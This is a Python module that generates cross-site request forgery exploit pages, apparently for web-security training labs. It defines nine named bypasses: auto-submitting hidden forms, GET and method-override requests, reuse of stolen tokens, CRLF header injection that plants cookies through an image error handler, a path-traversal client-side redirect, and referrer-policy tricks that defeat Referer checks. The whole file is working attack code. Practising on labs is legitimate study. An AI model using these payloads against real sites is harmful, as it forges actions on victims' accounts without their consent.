from __future__ import annotations

from dataclasses import dataclass
from typing import Callable
from urllib.parse import quote, urlencode

from ..client import host

_AUTO = "<script>document.forms[0].submit();</script>"
_IMG = '<img src="{src}" onerror="document.forms[0].submit();">'
_INJECT = "{lab}/?search=test%0d%0aSet-Cookie:%20{name}={value}%3b%20SameSite=None"
_NAV = '<script>document.location = "{url}"</script>'
_META = '<meta name="referrer" content="{policy}">'


@dataclass
class Ctx:
    lab: str
    action: str
    fields: dict[str, str]
    token_name: str = "csrf"
    token_value: str | None = None
    cookie_name: str = "csrfKey"
    cookie_value: str | None = None
    redirect: str = "/post/comment/confirmation"
    redirect_param: str = "postId"
    traversal: str = "1/../.."


@dataclass
class Form:
    lab: str
    action: str
    fields: dict[str, str]
    method: str = "POST"
    token_name: str = "csrf"
    token_value: str | None = None
    inject_name: str | None = None
    inject_value: str | None = None
    referrer: str | None = None
    prefix: str = ""

    def html(self) -> str:
        inputs = [f'<input type="hidden" name="{n}" value="{v}">' for n, v in self.fields.items()]
        if self.token_value is not None:
            inputs.append(f'<input type="hidden" name="{self.token_name}" value="{self.token_value}">')
        head = (_META.format(policy=self.referrer) if self.referrer is not None else "") + self.prefix
        form = f'<form method="{self.method}" action="{self.lab}{self.action}">' + "".join(inputs) + "</form>"
        if self.inject_name is not None:
            src = _INJECT.format(lab=self.lab, name=self.inject_name, value=self.inject_value)
            return head + form + _IMG.format(src=src)
        return head + form + _AUTO


@dataclass
class Nav:
    url: str

    def html(self) -> str:
        return _NAV.format(url=self.url)


@dataclass
class Bypass:
    name: str
    build: Callable[[Ctx], Form | Nav]
    needs_token: bool = False
    needs_cookie: bool = False


def _form(c: Ctx, **kw) -> Form:
    return Form(c.lab, c.action, c.fields, token_name=c.token_name, **kw)


def _method(c: Ctx) -> Form:
    return _form(c, method="GET")


def _missing(c: Ctx) -> Form:
    return _form(c)


def _reuse(c: Ctx) -> Form:
    return _form(c, token_value=c.token_value)


def _cookie_key(c: Ctx) -> Form:
    return _form(c, token_value=c.token_value, inject_name=c.cookie_name, inject_value=c.cookie_value)


def _cookie_dup(c: Ctx) -> Form:
    return _form(c, token_value="fake", inject_name=c.token_name, inject_value="fake")


def _method_override(c: Ctx) -> Nav:
    qs = urlencode({**c.fields, "_method": "POST"})
    return Nav(f"{c.lab}{c.action}?{qs}")


def _client_redirect(c: Ctx) -> Nav:
    query = "%26".join(f"{k}={quote(v)}" for k, v in c.fields.items())
    target = f"{c.traversal}{c.action}?{query}"
    return Nav(f"{c.lab}{c.redirect}?{c.redirect_param}={target}")


def _referer_absent(c: Ctx) -> Form:
    return _form(c, referrer="no-referrer")


def _referer_broken(c: Ctx) -> Form:
    push = f'<script>history.pushState("", "", "/?{host(c.lab)}")</script>'
    return _form(c, referrer="unsafe-url", prefix=push)


ALL = [
    Bypass("method", _method),
    Bypass("missing", _missing),
    Bypass("reuse", _reuse, needs_token=True),
    Bypass("cookie-key", _cookie_key, needs_token=True, needs_cookie=True),
    Bypass("cookie-dup", _cookie_dup),
    Bypass("method-override", _method_override),
    Bypass("client-redirect", _client_redirect),
    Bypass("referer-absent", _referer_absent),
    Bypass("referer-broken", _referer_broken),
]

BY_NAME = {b.name: b for b in ALL}
